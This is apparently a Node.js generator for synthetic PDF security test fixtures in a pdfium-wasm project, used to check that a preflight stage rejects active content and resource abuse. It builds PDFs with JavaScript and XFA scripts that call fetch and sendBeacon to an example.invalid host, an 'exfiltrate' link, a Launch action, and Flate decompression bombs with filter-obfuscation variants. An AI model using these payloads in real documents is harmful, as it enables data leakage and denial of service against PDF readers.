#!/usr/bin/env node
// Generates the synthetic active-content and resource-cap security fixtures.
// No input documents, customer data, or third-party content are used.
//
// Run from the repository root:
//   node packages/pdfium-wasm/test-fixtures/security/generate.mjs
import {createHash} from 'node:crypto';
import {mkdirSync, writeFileSync} from 'node:fs';
import {dirname, resolve} from 'node:path';
import {fileURLToPath} from 'node:url';
import {deflateSync, constants} from 'node:zlib';

const outputArgument = process.argv.indexOf('--output-dir');
const OUTPUT_DIR = outputArgument === -1
  ? dirname(fileURLToPath(import.meta.url))
  : resolve(process.argv[outputArgument + 1] ?? '');
if (outputArgument !== -1 && process.argv[outputArgument + 1] === undefined) {
  throw new Error('--output-dir requires a directory');
}
const INCLUDE_WORST_CASE = process.argv.includes('--include-worst-case');
const DECODED_STREAM_LIMIT = 64 * 1024 * 1024;
const LICENSE = 'MIT (synthetic, first-party fixture; no customer data)';
const SOURCE = 'packages/pdfium-wasm/test-fixtures/security/generate.mjs';

class PdfBuilder {
  constructor() {
    this.objects = [null];
  }

  reserve() {
    this.objects.push(null);
    return this.objects.length - 1;
  }

  set(number, body) {
    this.objects[number] = body;
    return number;
  }

  add(body) {
    return this.set(this.reserve(), body);
  }

  addRawStream(dictionary, data) {
    const bytes = Buffer.isBuffer(data) ? data : Buffer.from(data, 'latin1');
    return this.add(Buffer.concat([
      Buffer.from(`<< ${dictionary} >>\nstream\n`, 'latin1'),
      bytes,
      Buffer.from('\nendstream', 'latin1'),
    ]));
  }

  addStream(dictionary, data) {
    const bytes = Buffer.isBuffer(data) ? data : Buffer.from(data, 'latin1');
    return this.addRawStream(`${dictionary} /Length ${bytes.length}`, bytes);
  }

  build(root, trailer = '') {
    const chunks = [Buffer.from('%PDF-1.7\n%\xe2\xe3\xcf\xd3\n', 'latin1')];
    const offsets = [0];
    let offset = chunks[0].length;
    const emissionOrder = this.order ?? Array.from({length: this.objects.length - 1}, (_, index) => index + 1);
    if (
      new Set(emissionOrder).size !== this.objects.length - 1 ||
      emissionOrder.some((number) => number < 1 || number >= this.objects.length)
    ) {
      throw new Error('invalid object emission order');
    }
    for (const number of emissionOrder) {
      const object = this.objects[number];
      if (object === null) throw new Error(`unset PDF object ${number}`);
      const body = Buffer.isBuffer(object) ? object : Buffer.from(object, 'latin1');
      const prefix = Buffer.from(`${number} 0 obj\n`, 'latin1');
      const suffix = Buffer.from('\nendobj\n', 'latin1');
      offsets[number] = offset;
      chunks.push(prefix, body, suffix);
      offset += prefix.length + body.length + suffix.length;
    }
    const xrefOffset = offset;
    const xref = [`xref\n0 ${this.objects.length}\n`, '0000000000 65535 f \n'];
    for (let number = 1; number < this.objects.length; number++) {
      xref.push(`${String(offsets[number]).padStart(10, '0')} 00000 n \n`);
    }
    xref.push(
      `trailer\n<< /Size ${this.objects.length} /Root ${root} 0 R ${trailer} >>\n`,
      `startxref\n${xrefOffset}\n%%EOF\n`,
    );
    chunks.push(Buffer.from(xref.join(''), 'latin1'));
    return Buffer.concat(chunks);
  }
}

function document({catalog = '', page = '', mediaBox = '[0 0 612 792]', content, objects, trailer = ''}) {
  const pdf = new PdfBuilder();
  const root = pdf.reserve();
  const pages = pdf.reserve();
  const pageNumber = pdf.reserve();
  const annotations = [];
  pdf.set(root, `<< /Type /Catalog /Pages ${pages} 0 R ${catalog} >>`);
  pdf.set(pageNumber, '');
  const contents = content?.(pdf) ??
    pdf.addStream('', 'q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n');
  const objectTrailer = objects?.({pdf, page: pageNumber, annotations}) ?? '';
  pdf.set(pageNumber,
    `<< /Type /Page /Parent ${pages} 0 R /MediaBox ${mediaBox} ` +
    `/Resources << >> /Contents ${contents} 0 R ` +
    `/Annots [${annotations.map((number) => `${number} 0 R`).join(' ')}] ${page} >>`,
  );
  pdf.set(pages, `<< /Type /Pages /Kids [${pageNumber} 0 R] /Count 1 >>`);
  return pdf.build(root, trailer || objectTrailer);
}

function javascript() {
  const script = "globalThis.__pdfActiveContentExecuted=1;fetch('https://example.invalid/js-open');throw new Error('PDF JS EXECUTED');";
  const widgetScript = "globalThis.__pdfActiveContentExecuted=2;navigator.sendBeacon('https://example.invalid/js-widget','x');";
  return document({
    catalog: `/OpenAction << /S /JavaScript /JS (${script}) >> ` +
      `/Names << /JavaScript << /Names [(init) << /S /JavaScript /JS (${script}) >>] >> >>`,
    objects({pdf, page, annotations}) {
      annotations.push(pdf.add(
        `<< /Type /Annot /Subtype /Widget /FT /Btn /T (unsafeWidget) /P ${page} 0 R ` +
        `/Rect [300 660 360 700] /F 4 /AA << /O << /S /JavaScript /JS (${widgetScript}) >> >> >>`,
      ));
    },
  });
}

function launch() {
  return document({
    catalog: '/OpenAction << /S /Launch /F (security-launch-target.txt) ' +
      '/Win << /F (security-launch-target.txt) /O (open) /P ( detained ) >> >>',
  });
}

function uri() {
  return document({
    objects({pdf, page, annotations}) {
      annotations.push(pdf.add(
        `<< /Type /Annot /Subtype /Link /P ${page} 0 R /Rect [36 660 276 680] /Border [0 0 1] ` +
        `/A << /S /URI /URI (https://example.invalid/exfiltrate?pdf=secret) >> >>`,
      ));
    },
  });
}

// The embedded-file document keeps the file-spec object number in its catalog.
function embeddedFile() {
  const pdf = new PdfBuilder();
  const root = pdf.reserve();
  const pages = pdf.reserve();
  const page = pdf.reserve();
  const content = pdf.addStream('', 'q 0.4 0.2 0.1 rg 36 660 240 72 re f Q\n');
  const payload = pdf.addStream('/Type /EmbeddedFile /Subtype /text#2Fplain',
    'SYNTHETIC ATTACHMENT: this must never be saved or downloaded.\n');
  const fileSpec = pdf.add(
    `<< /Type /Filespec /F (not-a-download.txt) /UF (not-a-download.txt) ` +
    `/Desc (synthetic inactive attachment) /EF << /F ${payload} 0 R /UF ${payload} 0 R >> >>`,
  );
  pdf.set(root,
    `<< /Type /Catalog /Pages ${pages} 0 R ` +
    `/Names << /EmbeddedFiles << /Names [(not-a-download.txt) ${fileSpec} 0 R] >> >> >>`);
  pdf.set(page,
    `<< /Type /Page /Parent ${pages} 0 R /MediaBox [0 0 612 792] ` +
    `/Resources << >> /Contents ${content} 0 R /Annots [] >>`);
  pdf.set(pages, `<< /Type /Pages /Kids [${page} 0 R] /Count 1 >>`);
  return pdf.build(root);
}

function xfa() {
  const pdf = new PdfBuilder();
  const root = pdf.reserve();
  const pages = pdf.reserve();
  const page = pdf.reserve();
  const content = pdf.addStream('', 'q 0.15 0.55 0.25 rg 36 660 240 72 re f Q\n');
  const template = pdf.addStream('/Type /Xml', [
    '<?xml version="1.0"?>',
    '<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/" xmlns:xfa="http://www.xfa.org/schema/xfa-template/3.3/">',
    '<template><subform name="unsafe"><script contentType="application/x-javascript">',
    "globalThis.__pdfXfaScriptExecuted=1;fetch('https://example.invalid/xfa');",
    '</script><field name="inactive"><ui><textEdit/></ui></field></subform></template></xdp:xdp>',
  ].join(''));
  const datasets = pdf.addStream('/Type /Xml',
    '<?xml version="1.0"?><xfa:datasets xmlns:xfa="http://www.xfa.org/schema/xfa-data/1.0/"><xfa:data><inactive>SYNTHETIC</inactive></xfa:data></xfa:datasets>');
  pdf.set(root,
    `<< /Type /Catalog /Pages ${pages} 0 R ` +
    `/AcroForm << /Fields [] /XFA [ (template) ${template} 0 R (datasets) ${datasets} 0 R ] >> >>`);
  pdf.set(page,
    `<< /Type /Page /Parent ${pages} 0 R /MediaBox [0 0 612 792] ` +
    `/Resources << >> /Contents ${content} 0 R /Annots [] >>`);
  pdf.set(pages, `<< /Type /Pages /Kids [${page} 0 R] /Count 1 >>`);
  return pdf.build(root);
}

function hugePage() {
  return document({mediaBox: '[0 0 200000 200000]'});
}

let sharedBomb = null;
function compressedBomb() {
  // 64 MiB + 1 byte of NULs: highly compressible, but above the exact facade
  // cap. PDFium must never inflate this stream because preflight rejects it.
  sharedBomb ??= deflateSync(Buffer.alloc(DECODED_STREAM_LIMIT + 1), {
    level: constants.Z_BEST_COMPRESSION,
  });
  return sharedBomb;
}

function streamBomb() {
  return document({content: (pdf) => pdf.addStream('/Filter /FlateDecode', compressedBomb())});
}

function indirectFilterBomb() {
  return document({content: (pdf) => {
    const filter = pdf.add('/FlateDecode');
    return pdf.addStream(`/Filter ${filter} 0 R`, compressedBomb());
  }});
}

function escapedFilterBomb() {
  return document({
    content: (pdf) => pdf.addStream('/Filter /Flate#44ecode', compressedBomb()),
  });
}

function commentDelimitedBomb() {
  return document({
    content: (pdf) => pdf.addStream(
      '/Filter % a PDF comment between the key and value\n /FlateDecode /Synthetic (>>)',
      compressedBomb(),
    ),
  });
}

function indirectLength() {
  return document({content: (pdf) => {
    const data = deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n'));
    const length = pdf.add(String(data.length));
    return pdf.addRawStream(`/Filter /FlateDecode /Length ${length} 0 R`, data);
  }});
}

function forwardIndirectLength() {
  return document({content: (pdf) => {
    const data = deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n'));
    const length = pdf.reserve();
    const stream = pdf.addRawStream(`/Filter /FlateDecode /Length ${length} 0 R`, data);
    pdf.set(length, String(data.length));
    // Object 4 is deliberately emitted after object 5, with xref offsets rebuilt.
    pdf.order = [1, 2, 3, stream, length];
    return stream;
  }});
}

function duplicateLengthReference() {
  return document({content: (pdf) => {
    const data = deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n'));
    const length = pdf.reserve();
    const stream = pdf.addRawStream(`/Filter /FlateDecode /Length ${length} 0 R`, data);
    pdf.set(length, String(data.length));
    pdf.order = [1, 2, 3, stream, length, length];
    return stream;
  }});
}

function redefinedBackwardLength(kind) {
  // indirectLength() emits object 4 before the stream. A later object with the
  // same key is appended after EOF so preflight—not PDFium repair—must reject it.
  const base = indirectLength();
  const current = base.toString('latin1').match(/\n4 0 obj\n(\d+)\nendobj/)?.[1];
  if (current === undefined) throw new Error('backward length object not found');
  const value = kind === 'same'
    ? current
    : kind === 'different'
      ? String(Number(current) + 1)
      : '(redefined non-number)';
  return Buffer.concat([
    base,
    Buffer.from(`\n4 0 obj\n${value}\nendobj\n`, 'latin1'),
  ]);
}

function nonNumberLengthReference() {
  return document({content: (pdf) => {
    const data = deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n'));
    const length = pdf.add('(not a byte count)');
    return pdf.addRawStream(`/Filter /FlateDecode /Length ${length} 0 R`, data);
  }});
}

function missingLengthReference() {
  return document({content: (pdf) => {
    const data = deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n'));
    return pdf.addRawStream('/Filter /FlateDecode /Length 999 0 R', data);
  }});
}

function deepNesting() {
  const depth = 4000;
  return Buffer.from(
    `%PDF-1.7\n1 0 obj ${'['.repeat(depth)}0${']'.repeat(depth)} endobj\n%%EOF\n`,
    'latin1',
  );
}

function quadraticHeaders() {
  const fragment = Buffer.from('1 0 obj (', 'latin1');
  const bytes = Buffer.alloc(15 * 1024 * 1024);
  for (let offset = 0; offset < bytes.length; offset += fragment.length) {
    fragment.copy(bytes, offset, 0, Math.min(fragment.length, bytes.length - offset));
  }
  return bytes;
}

function corruptLength() {
  return document({content: (pdf) => {
    const data = deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n'));
    return pdf.addRawStream(`/Filter /FlateDecode /Length ${data.length - 1}`, data);
  }});
}

function missingLength() {
  return document({content: (pdf) => {
    const data = deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n'));
    return pdf.addRawStream('/Filter /FlateDecode', data);
  }});
}

function multipleFilters() {
  return document({content: (pdf) => {
    const data = deflateSync(deflateSync(
      Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n'),
    ));
    return pdf.addStream('/Filter [/FlateDecode /FlateDecode]', data);
  }});
}

function encryptedStream() {
  return document({
    content: (pdf) => pdf.addStream(
      '/Filter /FlateDecode',
      deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n')),
    ),
    objects({pdf}) {
      const encryption = pdf.add(
        '/Filter /Standard /V 1 /R 2 /O (synthetic-owner) /U (synthetic-user) /P -1',
      );
      return `/Encrypt ${encryption} 0 R`;
    },
  });
}

function xrefStreamDocument(withObjectStream) {
  const pdf = new PdfBuilder();
  const root = pdf.reserve();
  const pages = pdf.reserve();
  const page = pdf.reserve();
  const content = pdf.addStream('', 'q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n');
  const objectStream = withObjectStream ? pdf.reserve() : null;
  const resources = withObjectStream ? pdf.reserve() : null;
  const xref = pdf.reserve();
  pdf.set(root, `<< /Type /Catalog /Pages ${pages} 0 R >>`);
  pdf.set(page,
    `<< /Type /Page /Parent ${pages} 0 R /MediaBox [0 0 612 792] ` +
    `/Resources ${withObjectStream ? `${resources} 0 R` : '<< >>'} /Contents ${content} 0 R >>`,
  );
  pdf.set(pages, `<< /Type /Pages /Kids [${page} 0 R] /Count 1 >>`);

  const chunks = [Buffer.from('%PDF-1.7\n%\xe2\xe3\xcf\xd3\n', 'latin1')];
  const offsets = [0];
  let offset = chunks[0].length;
  for (let number = 1; number < pdf.objects.length; number++) {
    if (number === xref || number === objectStream || number === resources) continue;
    const body = Buffer.from(pdf.objects[number], 'latin1');
    const prefix = Buffer.from(`${number} 0 obj\n`, 'latin1');
    const suffix = Buffer.from('\nendobj\n', 'latin1');
    offsets[number] = offset;
    chunks.push(prefix, body, suffix);
    offset += prefix.length + body.length + suffix.length;
  }

  const compressed = [];
  if (withObjectStream) {
    const header = Buffer.from(`${resources} 0 `, 'latin1');
    const value = Buffer.from('<< >>', 'latin1');
    const bytes = Buffer.concat([header, value]);
    const data = deflateSync(bytes);
    const body = Buffer.concat([
      Buffer.from(
        `<< /Type /ObjStm /N 1 /First ${header.length} /Filter /FlateDecode /Length ${data.length} >>\nstream\n`,
        'latin1',
      ),
      data,
      Buffer.from('\nendstream', 'latin1'),
    ]);
    const prefix = Buffer.from(`${objectStream} 0 obj\n`, 'latin1');
    const suffix = Buffer.from('\nendobj\n', 'latin1');
    offsets[objectStream] = offset;
    chunks.push(prefix, body, suffix);
    offset += prefix.length + body.length + suffix.length;
    compressed.push({number: resources, objectStream, index: 0});
  }

  const xrefOffset = offset;
  const size = pdf.objects.length;
  const rowFor = (number) => {
    if (number === 0) return {type: 0, field2: 0, field3: 65535};
    const packed = compressed.find((entry) => entry.number === number);
    if (packed) return {type: 2, field2: packed.objectStream, field3: packed.index};
    if (number === xref) return {type: 1, field2: xrefOffset, field3: 0};
    if (offsets[number] === undefined) throw new Error(`missing xref offset for ${number}`);
    return {type: 1, field2: offsets[number], field3: 0};
  };
  const rows = [];
  for (let number = 0; number < size; number++) {
    const {type, field2, field3} = rowFor(number);
    const row = Buffer.alloc(7);
    row.writeUInt8(type, 0);
    row.writeUInt32BE(field2, 1);
    row.writeUInt16BE(field3, 5);
    rows.push(row);
  }
  const data = deflateSync(Buffer.concat(rows));
  const body = Buffer.concat([
    Buffer.from(
      `<< /Type /XRef /Size ${size} /W [1 4 2] /Root ${root} 0 R ` +
      `/Filter /FlateDecode /Length ${data.length} >>\nstream\n`,
      'latin1',
    ),
    data,
    Buffer.from('\nendstream', 'latin1'),
  ]);
  const prefix = Buffer.from(`${xref} 0 obj\n`, 'latin1');
  chunks.push(prefix, body, Buffer.from('\nendobj\n', 'latin1'));
  chunks.push(Buffer.from(`startxref\n${xrefOffset}\n%%EOF\n`, 'latin1'));
  return Buffer.concat(chunks);
}

const FIXTURES = [
  {
    id: 'javascript-openaction-widget-aa',
    file: 'javascript.pdf',
    bytes: javascript(),
    notes: '/OpenAction and a widget /AA execute globals, fetch/beacon, and throw if PDF JavaScript runs.',
  },
  {
    id: 'launch-openaction',
    file: 'launch.pdf',
    bytes: launch(),
    notes: '/OpenAction /Launch names a synthetic text file and Windows launch parameters.',
  },
  {
    id: 'uri-link',
    file: 'uri.pdf',
    bytes: uri(),
    notes: 'Link annotation with /URI https://example.invalid/exfiltrate?pdf=secret.',
  },
  {
    id: 'embedded-file',
    file: 'embedded-file.pdf',
    bytes: embeddedFile(),
    notes: '/Names /EmbeddedFiles /Filespec /EmbeddedFile payload that must remain inert.',
  },
  {
    id: 'xfa-template-datasets',
    file: 'xfa.pdf',
    bytes: xfa(),
    notes: 'XFA template+datasets packets with a script and external URL, plus a static page appearance.',
  },
  {
    id: 'huge-page-200000pt',
    file: 'huge-page.pdf',
    bytes: hugePage(),
    notes: '200000 x 200000 pt MediaBox; must fail the 14400 pt side and 25000000 pt^2 area caps.',
  },
  {
    id: 'flate-stream-bomb-64mib-plus-1',
    file: 'stream-bomb.pdf',
    bytes: streamBomb(),
    notes: 'FlateDecode content stream expands to 67108865 bytes; must fail the 64 MiB per-stream cap.',
  },
  {
    id: 'flate-stream-bomb-indirect-filter',
    file: 'stream-bomb-indirect-filter.pdf',
    bytes: indirectFilterBomb(),
    notes: 'The same bomb through an indirect /Filter reference; reference resolution must preserve the cap.',
  },
  {
    id: 'flate-stream-bomb-escaped-filter',
    file: 'stream-bomb-escaped-filter.pdf',
    bytes: escapedFilterBomb(),
    notes: 'The same bomb using the equivalent escaped name /Flate#44ecode; must fail the cap.',
  },
  {
    id: 'flate-stream-bomb-comment-dictionary',
    file: 'stream-bomb-comment-dictionary.pdf',
    bytes: commentDelimitedBomb(),
    notes: 'The same bomb with a comment between /Filter and its value plus a literal delimiter string.',
  },
  {
    id: 'flate-indirect-length',
    file: 'indirect-length.pdf',
    bytes: indirectLength(),
    notes: 'Valid Flate page whose /Length is an indirect scalar; must resolve and render.',
  },
  {
    id: 'flate-forward-indirect-length',
    file: 'forward-indirect-length.pdf',
    bytes: forwardIndirectLength(),
    notes: 'Valid Flate page whose scalar /Length object is emitted after the stream; must resolve and render with valid xref offsets.',
  },
  {
    id: 'duplicate-length-reference',
    file: 'duplicate-length-reference.pdf',
    bytes: duplicateLengthReference(),
    notes: 'Two definitions claim the same indirect /Length object number; the reference is ambiguous and must fail closed.',
  },
  {
    id: 'backward-length-redefined-same',
    file: 'backward-length-redefined-same.pdf',
    bytes: redefinedBackwardLength('same'),
    notes: 'A backward indirect length resolves, then a later object redefines the same key with the same number; ambiguity must still fail closed.',
  },
  {
    id: 'backward-length-redefined-different',
    file: 'backward-length-redefined-different.pdf',
    bytes: redefinedBackwardLength('different'),
    notes: 'A backward indirect length is later redefined with a different byte count; ambiguity must fail closed.',
  },
  {
    id: 'backward-length-redefined-non-number',
    file: 'backward-length-redefined-non-number.pdf',
    bytes: redefinedBackwardLength('non-number'),
    notes: 'A backward indirect length is later redefined as a literal string; ambiguity must fail closed before the engine.',
  },
  {
    id: 'non-number-length-reference',
    file: 'non-number-length-reference.pdf',
    bytes: nonNumberLengthReference(),
    notes: 'Indirect /Length resolves to a literal string rather than a byte count; must fail closed.',
  },
  {
    id: 'missing-length-reference',
    file: 'missing-length-reference.pdf',
    bytes: missingLengthReference(),
    notes: 'Indirect /Length points at an absent object; must fail closed rather than scanning unbounded stream bytes.',
  },
  {
    id: 'deep-nesting-work-budget',
    file: 'deep-nesting.pdf',
    bytes: deepNesting(),
    notes: 'Four thousand nested arrays; the nesting guard must reject before JavaScript stack exhaustion.',
  },
  // `quadratic-headers.pdf` is intentionally excluded from the committed and
  // provenance-tracked set. `--include-worst-case` materializes identical bytes
  // on demand; active-content.test.mjs constructs them in memory instead.
  {
    id: 'flate-object-stream',
    file: 'object-stream.pdf',
    bytes: xrefStreamDocument(true),
    notes: 'Valid object stream plus cross-reference stream; compressed containers must pass the bounded preflight.',
  },
  {
    id: 'flate-xref-stream',
    file: 'xref-stream.pdf',
    bytes: xrefStreamDocument(false),
    notes: 'Valid cross-reference stream without an object stream; must pass and render.',
  },
  {
    id: 'corrupt-stream-length',
    file: 'corrupt-length.pdf',
    bytes: corruptLength(),
    notes: 'A direct /Length that splits the encoded stream; preflight must fail closed instead of repairing.',
  },
  {
    id: 'missing-stream-length',
    file: 'missing-length.pdf',
    bytes: missingLength(),
    notes: 'A stream without /Length; preflight must fail closed as unsupported syntax.',
  },
  {
    id: 'nested-flate-compressed-count',
    file: 'multiple-filter.pdf',
    bytes: multipleFilters(),
    notes: 'Two valid stacked Flate filters; expansion remains a named residual and compressed bytes are counted.',
  },
  {
    id: 'encrypted-stream-unsupported',
    file: 'encrypted-stream.pdf',
    bytes: encryptedStream(),
    notes: 'An encrypted-document envelope with a Flate stream; encrypted streams fail closed before PDFium.',
  },
];

mkdirSync(OUTPUT_DIR, {recursive: true});
const provenance = {
  generator: SOURCE,
  license: LICENSE,
  synthetic: true,
  customerData: false,
  command: 'node packages/pdfium-wasm/test-fixtures/security/generate.mjs',
  runtime: {node: process.version, zlib: process.versions.zlib},
  fixtures: [],
};
for (const fixture of FIXTURES) {
  writeFileSync(resolve(OUTPUT_DIR, fixture.file), fixture.bytes);
  provenance.fixtures.push({
    id: fixture.id,
    path: `packages/pdfium-wasm/test-fixtures/security/${fixture.file}`,
    bytes: fixture.bytes.length,
    sha256: createHash('sha256').update(fixture.bytes).digest('hex'),
    source: SOURCE,
    license: LICENSE,
    notes: fixture.notes,
  });
  console.log(`${fixture.file}: ${fixture.bytes.length} bytes`);
}
if (INCLUDE_WORST_CASE) {
  const bytes = quadraticHeaders();
  writeFileSync(resolve(OUTPUT_DIR, 'quadratic-headers.pdf'), bytes);
  console.log(`quadratic-headers.pdf: ${bytes.length} bytes (optional, not tracked in provenance)`);
}
writeFileSync(resolve(OUTPUT_DIR, 'provenance.json'), `${JSON.stringify(provenance, null, 2)}\n`);
console.log(`wrote ${FIXTURES.length} fixtures and provenance.json`);
